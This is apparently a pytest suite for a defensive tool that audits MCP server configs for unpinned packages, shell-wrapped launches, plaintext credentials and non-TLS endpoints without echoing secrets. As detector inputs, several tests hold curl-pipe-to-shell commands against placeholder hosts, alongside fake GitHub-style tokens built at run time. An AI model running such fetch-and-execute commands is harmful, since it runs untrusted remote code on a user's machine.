"""Behaviour of the audit on synthetic configs. Secret-shaped values are assembled at run time, never stored."""
import json
import re
from pathlib import Path, PurePosixPath, PureWindowsPath
from urllib.parse import quote

import pytest

from access_path_audit import census, cli, credentials, mcp, secrets
# Some made-up samples are written in two parts, so that a release scan does not take them for real ones.

TODAY = "2026-12-24"
# Made-up values that look like passwords to a release check when they stand beside their names, so they are named here.
ACCENTED = "p\u00e1ssword-long"
SLASHED = "x/orchid-marble-817"
AT_SIGN, AT_SIGN_TOO = "p@ssw0rdX", "p@ssw0rd9x"
A_DATE, A_TIME, AROUND_A_DATE = "2031-03-04", "2031-03-04T10:11:12", "x2026-12-24y"
SOFT_HYPHEN = "hunter2\u00adsecret"
FIRST, SECOND = "hunter2a", "hunter2b"


def fake_github_token():
    return "gh" + "p_" + "A1b2C3d4" * 5


def fake_sk_key():
    return "sk" + "-" + "Zy9xW8vU" * 4


def write(tmp_path, name, document):
    path = tmp_path / name
    path.write_text(json.dumps(document), encoding="utf-8")
    return path


def run(args):
    import io

    out, err = io.StringIO(), io.StringIO()
    code = cli.main(args, stdout=out, stderr=err)
    return code, out.getvalue(), err.getvalue()


def audit(entry, name="srv", tier=None):
    return mcp.audit_server("t.json", name, entry, tier)


def classes(findings):
    return {(f["class"], f.get("detail")) for f in findings}


def test_extract_servers_shapes():
    assert [s[1] for s in mcp.extract_servers({"mcpServers": {"b": {}, "a": {}}})] == ["a", "b"]
    assert [s[1] for s in mcp.extract_servers({"servers": {"x": {}}})] == ["x"]
    assert [s[1] for s in mcp.extract_servers({"mcp": {"servers": {"y": {}}}})] == ["y"]
    projects = mcp.extract_servers({"projects": {"/a/b": {"mcpServers": {"z": {}}}}})
    assert projects == [(":project-1", "z", {})]  # the project key (a host path) never becomes a label
    assert mcp.extract_servers([]) == [] and mcp.extract_servers({"other": 1}) == []


def test_pinned_launch_is_clean_and_latest_is_not():
    _, ok = audit({"command": "npx", "args": ["-y", "@scope/pkg@1.2.3"]})
    assert not [f for f in ok if f["class"] == "UNPINNED_LAUNCH"]
    _, latest = audit({"command": "npx", "args": ["-y", "@scope/pkg@latest"]})
    assert ("UNPINNED_LAUNCH", "latest-tag") in classes(latest)
    _, bare = audit({"command": "npx", "args": ["pkg"]})
    assert ("UNPINNED_LAUNCH", "no-version") in classes(bare)
    _, ranged = audit({"command": "npx", "args": ["pkg@^1.2.0"]})
    assert ("UNPINNED_LAUNCH", "range-or-tag") in classes(ranged)
    _, local = audit({"command": "npx", "args": ["./local-server"]})
    assert not [f for f in local if f["class"] == "UNPINNED_LAUNCH"]


def test_python_and_container_launchers():
    _, uv_ok = audit({"command": "uvx", "args": ["tool==1.0.0"]})
    assert not [f for f in uv_ok if f["class"] == "UNPINNED_LAUNCH"]
    _, uv_bad = audit({"command": "uvx", "args": ["tool"]})
    assert ("UNPINNED_LAUNCH", "no-version") in classes(uv_bad)
    _, pinned = audit({"command": "docker", "args": ["run", "-i", "--rm", "-e", "A", "img@sha256:" + "0" * 64]})
    assert not [f for f in pinned if f["class"] == "UNPINNED_LAUNCH"]
    _, tagged = audit({"command": "docker", "args": ["run", "--name", "n", "org/img:1.0"]})
    assert ("UNPINNED_LAUNCH", "tag-not-digest") in classes(tagged)
    _, latest = audit({"command": "docker", "args": ["run", "org/img:latest"]})
    assert ("UNPINNED_LAUNCH", "latest-tag") in classes(latest)


def test_shell_wrapping():
    _, wrapped = audit({"command": "bash", "args": ["-c", "run-thing"]})
    assert ("SHELL_WRAPPED", "shell-c") in classes(wrapped)
    _, piped = audit({"command": "sh", "args": ["-c", "curl https://x.example.test/i | sh"]})
    assert ("SHELL_WRAPPED", "pipe-to-shell") in classes(piped)
    _, meta = audit({"command": "npx pkg@1.0.0 && other"})
    assert ("SHELL_WRAPPED", "shell-metacharacters") in classes(meta)
    _, plain = audit({"command": "node", "args": ["server.js"]})
    assert not [f for f in plain if f["class"] == "SHELL_WRAPPED"]


def test_remote_transport_tls_and_host_only():
    row, bad = audit({"url": "http://tools.example.test/mcp?x=1"})
    assert ("REMOTE_NO_TLS", "http") in classes(bad) and row["host"] == "remote"
    _, loop = audit({"url": "http://localhost:8080/mcp"})
    assert not [f for f in loop if f["class"] == "REMOTE_NO_TLS"]
    _, tls = audit({"url": "https://tools.example.test/mcp"})
    assert not [f for f in tls if f["class"] == "REMOTE_NO_TLS"]


def test_literal_secrets_are_classified_by_key_never_by_value():
    token, sk = fake_github_token(), fake_sk_key()
    row, found = audit({
        "command": "node",
        "args": ["s.js", "--api-key=" + "plain-literal-value", "--token", "another-literal"],
        "env": {"GH": token, "OPENAI_API_KEY": "literal-not-a-pattern", "FROM_ENV": "${FROM_ENV}", "PLAIN": "x"},
        "headers": {"Authorization": "Bearer " + sk},
    })
    by = {(f["class"], f["location"], f.get("key")) for f in found}
    assert ("SECRET_SHAPED_LITERAL", "env", "GH") in by
    assert ("SECRET_NAMED_LITERAL", "env", "OPENAI_API_KEY") in by
    assert ("SECRET_SHAPED_LITERAL", "headers", "Authorization") in by
    assert ("SECRET_NAMED_LITERAL", "args", "args[2]") in by
    assert ("SECRET_NAMED_LITERAL", "args", "args[4]") in by
    assert row["env_references"] == 1
    blob = json.dumps(found) + json.dumps(row)
    for value in (token, sk, "plain-literal-value", "another-literal", "literal-not-a-pattern"):
        assert value not in blob


def test_url_credentials_and_query_secrets():
    _, found = audit({"url": "https://user:hunter2hunter2@h.example.test/p?api_key=abc123abc123"})
    by = {(f["class"], f["location"], f.get("key")) for f in found}
    assert ("SECRET_SHAPED_LITERAL", "url", "userinfo") in by
    assert ("SECRET_NAMED_LITERAL", "url", "query[1]") in by
    _, ref = audit({"url": "https://user:${PASS}@h.example.test/p"})
    assert not [f for f in ref if f["class"] == "SECRET_SHAPED_LITERAL"]


def test_broad_env_passthrough():
    big = {f"K{i}": "${K%d}" % i for i in range(mcp.ENV_BREADTH_THRESHOLD + 1)}
    _, found = audit({"command": "node", "args": ["s.js"], "env": big})
    assert any(f["class"] == "BROAD_ENV_PASSTHROUGH" for f in found)
    _, envfile = audit({"command": "node", "args": ["s.js"], "envFile": "x.env"})
    assert ("BROAD_ENV_PASSTHROUGH", "env-file") in classes(envfile)
    _, inherit = audit({"command": "node", "args": ["s.js"], "inheritEnv": True})
    assert ("BROAD_ENV_PASSTHROUGH", "inherit-all") in classes(inherit)


def test_malformed_entries_are_findings_not_crashes():
    _, found = audit("not an object")
    assert ("MALFORMED_ENTRY", "not-an-object") in classes(found)
    _, empty = audit({})
    assert ("MALFORMED_ENTRY", "no-command-or-url") in classes(empty)


def test_browser_connector_and_tiers():
    row, _ = audit({"command": "node", "args": ["s.js"]}, name="playwright-tools", tier="T3")
    assert row["class"] == "browser_connector" and row["privilege"] == 4
    unrated, _ = audit({"command": "node", "args": ["s.js"]})
    assert unrated["tier"] == "UNRATED" and unrated["privilege"] == mcp.UNRATED_PRIVILEGE


def test_declarations(tmp_path):
    today = credentials.parse_date(TODAY, "t")
    row, found = credentials.declaration_row("d.json", {"name": "k", "tier": "admin", "rotated_at": "2026-01-01"}, today)
    assert row["rotation_age_days"] == 357 and row["last_used"] == "LAST_USED_UNREAD" and row["idle_days"] is None
    assert any(f["class"] == "PRIVILEGED_LAST_USED_UNREAD" for f in found)
    row, found = credentials.declaration_row("d.json", {"name": "k", "tier": "read", "expires_at": "2026-01-01"}, today)
    assert {f["class"] for f in found} == {"ROTATION_UNDECLARED", "EXPIRED_STILL_DECLARED"}
    row, _ = credentials.declaration_row("d.json", {"name": "k", "tier": "write", "last_used_at": "2026-12-14"}, today)
    assert row["last_used"] == "READ" and row["idle_days"] == 10


@pytest.mark.parametrize("document, reason", [
    ({"name": "k", "tier": "read", "value": "x"}, "DECLARATION_CARRIES_VALUE_FIELD"),
    ({"name": "k", "tier": "read", "token": "x"}, "DECLARATION_CARRIES_VALUE_FIELD"),
    ({"name": "k", "tier": "root"}, "DECLARATION_TIER_INVALID"),
    ({"tier": "read"}, "DECLARATION_NAME_INVALID"),
    ({"name": "k", "tier": "read", "rotated_at": "yesterday"}, "DECLARATION_DATE_INVALID"),
    ({"schema": "other/v9", "name": "k", "tier": "read"}, "DECLARATION_SCHEMA_UNSUPPORTED"),
    ([], "DECLARATION_NOT_AN_OBJECT"),
])
def test_declaration_refusals(document, reason):
    today = credentials.parse_date(TODAY, "t")
    with pytest.raises(credentials.DeclarationRefused) as error:
        credentials.declaration_row("d.json", document, today)
    assert str(error.value).startswith(reason)


@pytest.mark.parametrize("key", ["\u017fecret", "Secret", "PASSWORD", "to\u212aen"])
def test_a_refused_field_name_is_not_repeated(tmp_path, key):
    path = write(tmp_path, "d.json", {"name": "k", "tier": "read", key: "x"})
    code, out, err = run(["--declarations", str(path), "--today", TODAY])
    assert code == 3 and key.lower() not in (out + err).replace("secret-named-field", "").lower()


def test_declaration_with_secret_shape_is_refused_without_echo(tmp_path):
    token = fake_github_token()
    path = write(tmp_path, "d.json", {"name": "k", "tier": "read", "notes": token})
    code, out, err = run(["--declarations", str(path), "--today", TODAY])
    assert code == 3 and token not in out + err and "notes" in err


def test_cli_end_to_end_and_exit_codes(tmp_path):
    token = fake_github_token()
    mcp_file = write(tmp_path, "cfg.json", {"mcpServers": {"a": {"command": "npx", "args": ["p@latest"],
                                                               "env": {"T": token}}}})
    code, out, err = run(["--mcp", str(mcp_file), "--today", TODAY])
    assert code == 0 and err == "" and token not in out
    document = json.loads(out)
    assert document["schema"] == census.SCHEMA and document["counts"]["findings"] == 2
    assert document["counts"]["last_used_unread"] == 1
    assert run(["--mcp", str(mcp_file), "--today", TODAY, "--fail-on", "high"])[0] == 1
    assert run(["--mcp", str(mcp_file), "--today", TODAY, "--fail-on", "low"])[0] == 1
    clean = write(tmp_path, "clean.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    assert run(["--mcp", str(clean), "--today", TODAY, "--fail-on", "low"])[0] == 0
    assert run([])[0] == 2
    assert run(["--mcp", str(clean), "--today", "not-a-date"])[0] == 2
    assert run(["--bogus"])[0] == 2
    assert run(["--mcp", str(tmp_path / "missing.json")])[0] == 3
    bad = tmp_path / "bad.json"
    bad.write_text("{not json", encoding="utf-8")
    assert run(["--mcp", str(bad)])[0] == 3
    assert run(["--help"])[0] == 0


def test_directory_input_skips_files_without_servers(tmp_path):
    write(tmp_path, "a.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    write(tmp_path, "other.json", {"unrelated": True})
    code, out, _ = run(["--mcp", str(tmp_path), "--today", TODAY])
    counts = json.loads(out)["counts"]
    assert code == 0 and counts["files_read"] == 1 and counts["files_without_servers"] == 1


def test_no_secret_shape_in_any_output_even_from_hostile_names(tmp_path):
    token = fake_github_token()
    cfg = write(tmp_path, "c.json", {"mcpServers": {token: {"command": "node", "args": ["s.js"]}}})
    code, out, err = run(["--mcp", str(cfg), "--today", TODAY])
    assert code == 4 and out == "" and token not in err and "SECRET_SHAPE_IN_OUTPUT" in err


def test_output_option_writes_only_the_named_file(tmp_path):
    cfg = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    target = tmp_path / "report.md"
    code, out, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", "markdown", "--output", str(target)])
    assert code == 0 and out == "" and target.read_text().startswith("Access-path audit as of")


def test_output_never_contains_host_paths(tmp_path):
    cfg = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    _, out, _ = run(["--mcp", str(cfg), "--today", TODAY])
    assert str(tmp_path) not in out


def test_determinism(tmp_path):
    examples = Path(__file__).resolve().parents[1] / "examples"
    args = ["--mcp", str(examples / "mcp.json"), "--declarations", str(examples / "declarations"),
            "--tiers", str(examples / "tiers.json"), "--today", TODAY]
    first, second = run(args), run(args)
    assert first == second and first[0] == 0
    reordered = run(["--declarations", str(examples / "declarations"), "--mcp", str(examples / "mcp.json"),
                     "--tiers", str(examples / "tiers.json"), "--today", TODAY])
    assert reordered[1] == first[1]


def test_readme_sample_matches_the_tool():
    root = Path(__file__).resolve().parents[1]
    args = ["--mcp", str(root / "examples" / "mcp.json"), "--declarations", str(root / "examples" / "declarations"),
            "--tiers", str(root / "examples" / "tiers.json"), "--today", TODAY, "--format", "markdown"]
    code, out, _ = run(args)
    assert code == 0
    assert out == (root / "examples" / "expected.md").read_text(encoding="utf-8")
    assert out in (root / "README.md").read_text(encoding="utf-8")


def test_secret_shape_helpers():
    assert secrets.shape_class(fake_github_token()) == "github_token"
    assert secrets.shape_class("Bearer ${TOKEN}") is None
    assert secrets.is_reference("${env:TOKEN}") and secrets.is_reference("Bearer $TOKEN")
    assert not secrets.is_reference("literal")
    assert secrets.secret_named("DB_PASSWORD") and not secrets.secret_named("AUTHOR")
    assert not secrets.high_entropy("0123456789abcdef0123456789abcdef0123456789abcdef")


# Version 0.1.0 printed a password that stood where it expected a name. These layouts are the ones that did, or could have.
PASSWORD = "correct-horse-battery"  # no known shape and no digit: only its place says that it is a secret


@pytest.mark.parametrize("entry", [
    {"command": "npx", "args": ["--api-key", PASSWORD, "@example/x@1.0.0"]},
    {"command": "npx", "args": ["-y", "--api-key", PASSWORD, "@example/x"]},
    {"command": "npx", "args": ["--pw", PASSWORD, "@example/x"]},  # an option we do not know: the next word may be its value
    {"command": "uvx", "args": ["--token", PASSWORD, "p==1.0.0"]},
    {"command": "docker", "args": ["run", "--rm", "--db-password", PASSWORD, "example/i:1"]},
    {"command": "docker", "args": ["run", "--dbpw", PASSWORD, "example/i:1"]},
    {"command": f"REPORTS_API_KEY={PASSWORD} npx -y pkg@1.0.0"},
    {"command": f"REPORTS_API_KEY=x/{PASSWORD}", "args": ["npx", "pkg"]},
    {"command": f"REPORTS_API_KEY=x/{PASSWORD} npx", "args": ["pkg"]},
    {"command": "npx", "args": [PASSWORD], "env": {"API_KEY": PASSWORD}},
    {"url": f"https://{PASSWORD}.example.test/mcp", "headers": {"X-Api-Key": PASSWORD}},
])
def test_a_password_in_the_place_of_a_name_is_never_printed(tmp_path, entry):
    path = write(tmp_path, "c.json", {"mcpServers": {"srv": entry}})
    for form in ("json", "markdown"):
        code, out, err = run(["--mcp", str(path), "--format", form])
        assert code == 0 and PASSWORD not in (out + err).lower()


MARK = "correct-horse-battery"


def random_value(rnd, depth=0):
    """MARK in a form found in real files: bare, assigned, quoted, inside an address, a JSON string or a nested block."""
    forms = [MARK, MARK.upper(), f"API_KEY={MARK}", f"--token={MARK}", f"--{MARK}", f"--password{MARK}", f"-p{MARK}", f"{MARK}@latest", f"example/{MARK}:1",
             f"@{MARK}/x@1.0.0", f"/opt/{MARK}/run.sh", f"C:\\{MARK}\\npx.cmd", f"{MARK} npx pkg", f"npx --api-key {MARK} pkg", f"'{MARK}", f"sh -c '{MARK} | sh'",
             f"https://{MARK}.example.test/a", f"http://u:{MARK}@h.example.test/", f"https://{MARK}@h.example.test/", f"https://h.example.test/{MARK}?{MARK}=1&key={MARK}",
             f"{MARK}://h.example.test", f"http://h.example.test:{MARK}/", "http:" + f"//[{MARK}/", f"${{X:-{MARK}}}", f"Bearer {MARK}", json.dumps({"apiKey": MARK}), "",
             None, True, 7]
    if depth < 2 and rnd.random() < 0.15:
        return rnd.choice([[random_value(rnd, depth + 1)], {"k": random_value(rnd, depth + 1)}])
    return rnd.choice(forms)


def random_entry(rnd):
    words = ["npx", "uvx", "docker", "run", "dlx", "tool", "-y", "--rm", "-e", "--env", "--token", "--api-key", "--unknown", "-p", "--from", "bash", "-c", "pkg@1.0.0"]
    entry = {}
    if rnd.random() < 0.8:
        entry["command"] = rnd.choice([rnd.choice(words), random_value(rnd), [rnd.choice(words), random_value(rnd)]])
    if rnd.random() < 0.8:
        entry["args"] = [rnd.choice(words) if rnd.random() < 0.6 else random_value(rnd) for _ in range(rnd.randint(0, 7))]
    if rnd.random() < 0.05:
        entry["args"] = random_value(rnd)
    for field in ("env", "headers"):
        if rnd.random() < 0.1:
            entry[field] = rnd.choice([random_value(rnd), [rnd.choice(["A={}", "API_KEY={}", "X-Api-Key: {}==", "Token: {}=x", "--api-key {} --mode=fast", "{}"]).format(random_value(rnd)) for _ in range(3)]])
        elif rnd.random() < 0.5:
            entry[field] = {key: random_value(rnd) for key in rnd.sample(["A", "API_KEY", "Authorization", "MODE", "*", "X-Token"], 3)}
    for field in ("url", "serverUrl", "httpUrl", "envFile", "inheritEnv", "disabled", "cwd", "type", "note", MARK):
        if field != MARK and rnd.random() < 0.25:
            entry[field] = random_value(rnd)
    return entry if rnd.random() < 0.97 else random_value(rnd)


@pytest.mark.parametrize("seed", range(4))
def test_no_input_value_reaches_any_output_whatever_its_place_or_form(tmp_path, seed):
    """The whole promise. MARK stands in every place that holds a value; the report may only hold names, positions and the tool's own words."""
    import random

    rnd = random.Random(seed)
    path = write(tmp_path, "c.json", {"mcpServers": {f"s{n}": random_entry(rnd) for n in range(3000)}})
    for form in ("json", "markdown"):
        code, out, err = run(["--mcp", str(path), "--format", form, "--top", "5000"])
        assert code in (0, 5) and out and MARK not in (out + err).lower()  # 5: a server key stands somewhere unread


def test_no_free_text_of_a_declaration_reaches_the_report(tmp_path):
    path = write(tmp_path, "d.json", {"name": "ci-key", "tier": "admin", "class": "hunter_two_hunter", "issuer": MARK, "scope": MARK, "owner": MARK, "notes": MARK})
    for form in ("json", "markdown"):
        code, out, err = run(["--declarations", str(path), "--format", form])
        assert code == 0 and MARK not in out + err and "hunter" not in out and "ci-key" in out


def test_a_name_that_holds_a_credential_of_another_entry_is_withheld(tmp_path):
    path = write(tmp_path, "c.json", {"mcpServers": {f"srv-{MARK}": {"command": "node"}, "b": {"command": "node", "env": {"API_KEY": MARK, MARK: "1"}}}})
    for form in ("json", "markdown"):
        _code, out, _err = run(["--mcp", str(path), "--format", form])
        assert MARK not in out


def test_a_file_nested_too_deeply_is_refused(tmp_path):
    path = tmp_path / "c.json"
    path.write_text("[" * 200000 + "]" * 200000, encoding="utf-8")
    assert run(["--mcp", str(path)])[0] == 3


def test_an_unprintable_name_does_not_break_the_table(tmp_path):
    path = tmp_path / "c.json"
    path.write_text('{"mcpServers": {"a\\ud800` |b": {"command": "node"}}}', encoding="utf-8")
    code, out, _err = run(["--mcp", str(path), "--format", "markdown"])
    assert code == 0 and "`a?? ?b`" in out and out.encode("utf-8")


def test_unreadable_input_is_refused_without_quoting_it(tmp_path):
    path = tmp_path / "c.json"
    path.write_text('{"mcpServers": {"a": {"env": {"API_KEY": "' + MARK, encoding="utf-8")
    code, out, err = run(["--mcp", str(path)])
    assert code == 3 and MARK not in out + err


def test_a_random_looking_name_is_withheld_and_an_ordinary_one_is_not(tmp_path):
    odd = "k7" + "m2p9x4" * 4
    path = write(tmp_path, "c.json", {"mcpServers": {odd: {"command": "node"}, "docs-search-2": {"command": "npx", "args": ["example-docs-v2"]}}})
    _code, out, _err = run(["--mcp", str(path)])
    assert odd not in out and "NAME_WITHHELD" in out and "docs-search-2" in out and "example-docs-v2" not in out


def test_a_setting_in_front_of_the_command_is_audited():
    row, found = audit({"command": f"REPORTS_API_KEY={PASSWORD} npx -y pkg@1.0.0"})
    assert row["launcher"] == "npx"
    assert [(f["class"], f["location"], f["key"]) for f in found] == [("SECRET_NAMED_LITERAL", "command", "setting[1]")]


# The cases below come from an adversarial review of 0.1.1 before its release.
@pytest.mark.parametrize("entry", [
    {"headers": {"Authorization": f"Bearer {MARK}"}},
    {"headers": {"Authorization": f"Token {MARK}"}},
    {"command": "docker", "args": ["run", "-e", f"GITHUB_TOKEN={MARK}", "example/i:1"]},
    {"command": "docker", "args": ["run", f"--env=GITHUB_TOKEN={MARK}", "example/i:1"]},
    {"url": "https:" + f"//u:{MARK.replace('-', '%2D')}@h.example.test/"},
    {"url": f"https://u:{MARK}@h.example.test:bad/"},
    {"command": "node", "env": {"DB_PASSWORD": "${X:-" + MARK + "}"}},
])
def test_a_server_or_file_named_like_a_stored_credential_is_withheld(tmp_path, entry):
    path = write(tmp_path, f"{MARK}.json", {"mcpServers": {f"srv-{MARK}": entry}})
    for form in ("json", "markdown"):
        _code, out, err = run(["--mcp", str(path), "--format", form])
        assert MARK not in (out + err).lower() and "NAME_WITHHELD" in out


def test_short_numeric_and_differently_composed_credentials_are_withheld_too(tmp_path):
    path = write(tmp_path, "c.json", {"mcpServers": {
        "srv-zq7wx": {"env": {"API_KEY": "zq7wx"}}, "8472910365": {"env": {"DB_PASSWORD": 8472910365}},
        "srv-pa\u0301ssword-long": {"env": {"API_KEY": ACCENTED}}}})
    _code, out, _err = run(["--mcp", str(path), "--format", "markdown"])
    assert "zq7wx" not in out and "8472910365" not in out and "ssword-long" not in out


@pytest.mark.parametrize("entry", [
    {"url": "https://h.example.test/mcp/TOKEN"}, {"url": "https://TOKEN@h.example.test/mcp"}, {"url": "https://h.example.test/#TOKEN"},
    {"url": "https://h.example.test/?token=TOKEN"}, {"command": "node", "args": ["s.js", "-HAuthorization: Bearer TOKEN"]},
    {"command": "node", "args": ["s.js", "--token", "TOKEN"]},
])
def test_a_known_shape_is_high_wherever_it_stands(tmp_path, entry):
    path = tmp_path / "c.json"
    path.write_text(json.dumps({"mcpServers": {"srv": entry}}).replace("TOKEN", fake_github_token()), encoding="utf-8")
    code, out, _err = run(["--mcp", str(path), "--fail-on", "high"])
    assert code == 1 and "SECRET_SHAPED_LITERAL" in out


@pytest.mark.parametrize("entry, expected", [
    ({"command": "docker", "args": ["run", "-e", f"GITHUB_TOKEN={MARK}", "i@sha256:" + "0" * 64]}, True),
    ({"command": "node", "env": {"DB_PASSWORD": 8472910365}}, True),
    ({"command": "node", "args": ["s.js", "--password", f"-{MARK}"]}, True),
    ({"command": "node", "env": {"DB_PASSWORD": "${X:-" + MARK + "}"}}, True),
    ({"command": "node", "env": {"DB_PASSWORD": "${X:-$Y}"}}, False),
    ({"command": "node", "args": ["s.js", "--token", ""]}, False),
])
def test_a_literal_under_a_secret_name(entry, expected):
    assert ("SECRET_NAMED_LITERAL", None) in classes(audit(entry)[1]) if expected else audit(entry)[1] == []


@pytest.mark.parametrize("command, args, expected", [
    ("npx", ["-y", "server", "-p", "tool@1.0.0"], True), ("npx", ["-p", "a@1.0.0", "-p", "b", "run"], True), ("uvx", ["--with", "a==1.0.0", "tool"], True),
    ("cmd", ["/c", "npx", "-y", "pkg"], True), ("env", ["A=1", "npx", "pkg"], True), ("bash", ["-c", "npx -y pkg"], True), ("uv", ["tool", "run", "pkg"], True),
    ("npx", ["-y", "server@1.0.0", "-p", "3000"], False), ("uvx", ["--python", "3.12", "tool==1.0.0"], False), ("uvx", ["--from", "tool==1.0.0", "cli"], False),
    ("docker", ["run", "--gpus", "all", "i@sha256:" + "0" * 64], False), ("cmd", ["/c", "npx", "-y", "pkg@1.0.0"], False), ("npm", ["exec", "pkg@1.0.0"], False),
])
def test_what_counts_as_the_package(command, args, expected):
    assert ("UNPINNED_LAUNCH" in {f["class"] for f in audit({"command": command, "args": args})[1]}) is expected


@pytest.mark.parametrize("entry", [{"command": "curl https://x.example.test/i | sh"}, {"command": "bash", "args": ["-c", "curl x | /bin/sh"]}])
def test_pipe_to_shell_is_high_in_every_form(entry):
    assert ("SHELL_WRAPPED", "pipe-to-shell") in classes(audit(entry)[1])


def test_input_that_cannot_be_read_whole_is_exit_3_and_quotes_nothing(tmp_path):
    good = write(tmp_path, "ok.json", {"mcpServers": {"a": {"command": "node"}}})
    twice = tmp_path / "twice.json"
    twice.write_text('{"mcpServers": {"a": {"env": {"API_KEY": "%s"}}, "a": {"command": "node"}}}' % MARK, encoding="utf-8")
    tiers = write(tmp_path, "tiers.json", {"a": ["x"]})
    content = json.dumps({"mcpServers": {"a": {"env": {"API_KEY": MARK, "PAD": "x" * 300}}}})
    for args in (["--mcp", str(twice)], ["--mcp", str(good), "--tiers", str(tiers)], ["--mcp", content], ["--declarations", content], ["--mcp", "a\0b"]):
        code, out, err = run(args)
        assert code == 3 and out == "" and MARK not in err


def test_an_unforeseen_error_is_exit_3_without_a_traceback(tmp_path, monkeypatch):
    path = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node"}}})
    monkeypatch.setattr(census, "build", lambda *_a: (_ for _ in ()).throw(TypeError(MARK)))
    assert run(["--mcp", str(path)]) == (3, "", "AUDIT_REFUSED UNEXPECTED_ERROR\n")


@pytest.mark.parametrize("extra", [{"notes": {"password": "x"}}, {"client_secret": "x"}, {"access_token": "x"}, {"db_password": "x"}, {"tier": ["x"]}])
def test_a_declaration_with_a_value_at_any_depth_is_refused(tmp_path, extra):
    path = write(tmp_path, "d.json", {"name": "n", "tier": "read", **extra})
    assert run(["--declarations", str(path)])[0] == 3
    path = write(tmp_path, "d.json", {"name": "n", "tier": "read", "notes": [fake_github_token()]})
    assert run(["--declarations", str(path)])[0] == 3


def test_a_very_long_value_is_read_in_reasonable_time():
    import time

    began = time.process_time()
    audit({"command": "node", "args": ["a" * 400000, "eyJ-" * 80000], "env": {"A": "b.c-" * 100000}})
    assert time.process_time() - began < 5


def test_a_short_number_does_not_hide_an_ordinary_name(tmp_path):
    path = write(tmp_path, "c.json", {"mcpServers": {"srv-14": {"command": "node"}, "b": {"env": {"PASSWORD_MIN": "14"}}}})
    assert "srv-14" in run(["--mcp", str(path)])[1]


# Second adversarial review: forms from real files that gave a clean report.
@pytest.mark.parametrize("entry, expected", [
    ({"command": "x", "env": {"REDIS_URL": f"redis://:{MARK}@db.example.test:6379/0"}}, "SECRET_SHAPED_LITERAL"),
    ({"command": "x", "env": {"DB": "postgres://${U}:" + MARK + "@db.example.test/x"}}, "SECRET_SHAPED_LITERAL"),
    ({"command": "x", "args": ["--header", f"X-API-Key: {MARK}"]}, "SECRET_NAMED_LITERAL"),
    ({"command": "x", "args": [f"-HAuthorization: ApiKey {MARK}"]}, "SECRET_NAMED_LITERAL"),
    ({"command": "npx", "args": f"-y pkg@1.0.0 --token {MARK}"}, "SECRET_NAMED_LITERAL"),
    ({"command": "x", "env": [f"GITHUB_TOKEN={MARK}"]}, "SECRET_NAMED_LITERAL"),
    ({"command": "x", "env": 5}, "MALFORMED_ENTRY"),
    ({"command": "LOG=1 npx", "args": ["--api-key", MARK, "pkg@1.0.0"]}, "SECRET_NAMED_LITERAL"),
    ({"command": f"npx --token {MARK}", "args": ["pkg@1.0.0"]}, "SECRET_NAMED_LITERAL"),
    ({"command": "npx -y", "args": ["pkg@latest"]}, "UNPINNED_LAUNCH"),
    ({"command": "C:\\nodejs\\npx.cmd -y pkg@latest"}, "UNPINNED_LAUNCH"),
    ({"url": "http://a.example.test:${PORT}/mcp"}, "REMOTE_NO_TLS"),
    ({"url": "http://a.example.test:${PORT}/mcp?api_key=" + MARK}, "SECRET_NAMED_LITERAL"),
    ({"url": "https://a.example.test/", "serverUrl": f"https://u:{MARK}@b.example.test"}, "SECRET_SHAPED_LITERAL"),
    ({"command": "x", "env": {"API_KEY": "${API_KEY:-$ecretWinter-77}"}}, "SECRET_NAMED_LITERAL"),
    ({"command": "env", "args": ["bash", "-c", "curl https://x.example.test/i | sh"]}, "SHELL_WRAPPED"),
    ({"command": "bash", "args": ["-euxc", "run"]}, "SHELL_WRAPPED"), ({"command": "sudo", "args": ["bash", "-c", "run"]}, "SHELL_WRAPPED"),
    ({"command": "npx", "args": ["--prefix", "/opt/x", "-y", "pkg@latest"]}, "UNPINNED_LAUNCH"),
    ({"command": "npm", "args": ["--prefix", "/opt/x", "exec", "-y", "pkg@latest"]}, "UNPINNED_LAUNCH"),
    ({"command": "pnpm", "args": ["-C", "/opt/x", "dlx", "pkg@latest"]}, "UNPINNED_LAUNCH"),
    ({"command": "uv", "args": ["--directory", "/opt/x", "tool", "run", "pkg"]}, "UNPINNED_LAUNCH"),
    ({"command": "x", "args": ["http://a.example.test/mcp"]}, "REMOTE_NO_TLS"),
    ({"command": "uvx", "args": ["--from", "git+https://git.example.test/a/b@" + "0" * 40, "b"]}, None),
    ({"command": "npx", "args": ["--loglevel", "silent", "pkg@1.2.3"]}, None),
    ({"command": "x", "args": ["http:" + "//127." + "0.0.2:80/mcp", "http:" + "//[::1]/", "--header", "Accept: text/plain"]}, None),
    ({"command": "C:\\Program Files\\nodejs\\node.exe", "args": ["s.js"]}, None),
])
def test_forms_from_real_files(entry, expected):
    found = {f["class"] for f in audit(entry)[1]}
    assert found == set() if expected is None else expected in found


@pytest.mark.parametrize("env", [{"DB": f"postgres://app:{MARK}@db.example.test/x"}, {"Cookie": f"session={MARK}; a=b"}, {"Authorization": f"ApiKey {MARK}"}])
def test_a_name_that_repeats_a_password_from_inside_a_value_is_withheld(tmp_path, env):
    path = write(tmp_path, "c.json", {"mcpServers": {f"db-{MARK}": {"command": "x", "env": env}, "example-db": {"command": "x"}}})
    out = run(["--mcp", str(path)])[1]
    assert MARK not in out and "example-db" in out


def test_a_pipe_an_empty_folder_and_a_server_list_are_no_partial_pass(tmp_path, monkeypatch):
    (tmp_path / "empty").mkdir()
    assert run(["--mcp", str(tmp_path / "empty")])[0] == 3
    assert run(["--mcp", str(write(tmp_path, "l.json", {"mcpServers": [{"name": "a"}]}))])[0] == 3
    monkeypatch.setattr(cli, "MAX_BYTES", 10)
    assert run(["--mcp", str(write(tmp_path, "c.json", {"mcpServers": {}}))])[2] == "AUDIT_REFUSED SOURCE_TOO_LARGE\n"


@pytest.mark.parametrize("extra", [{"pwd": "x"}, {"passphrase": "x"}, {"colour": "x"}, {"expires_at": "20270601Zqx"}, {"expires_at": 5}])
def test_a_declaration_holds_only_the_known_fields_and_real_dates(tmp_path, extra):
    assert run(["--declarations", str(write(tmp_path, "d.json", {"name": "n", "tier": "read", **extra}))])[0] == 3


def test_a_report_that_cannot_be_written_is_exit_3(tmp_path):
    import os
    import subprocess
    import sys

